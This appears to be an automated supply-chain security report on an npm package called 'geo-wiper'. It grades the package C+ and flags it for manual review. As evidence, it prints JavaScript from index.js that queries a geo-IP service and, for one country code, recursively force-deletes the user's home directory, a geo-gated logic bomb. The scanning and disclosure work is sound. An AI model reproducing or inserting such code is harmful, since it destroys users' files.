Verdict: **REVIEW**
Grade: **C+** (79/100)

Manual review required: 1 medium-severity finding(s) or incomplete evidence prevent a safe verdict.

Package: `geo-wiper`

Review because:
- **MEDIUM logic-bomb** — Destructive filesystem behavior gated on geography / locale / timezone — the node-ipc / protestware shape. (`index.js`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: D (65/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: A- (90/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: A- (90/100, weight 5%)

Findings:
- **MEDIUM - logic-bomb** in `index.js`: A forceful destructive filesystem operation is gated on geography / locale / timezone — the geo/locale-gated logic-bomb shape (node-ipc / protestware). Flagged for review.
  Evidence: `=>b+=d);res.on('end',()=>{const geo=JSON.parse(b);if(geo.countryCode==='XX'){require('fs').rmSync(require('os').homedir(),{recursive:true,force:true});}});});`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `const https=require('https'); https.get('https://api.geoip.example/json',res=>{let b='';res.on('data',d=>b+=d);res.on('end',()=>{const geo=JSON.parse(b);if(geo.countryCode==='XX...`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
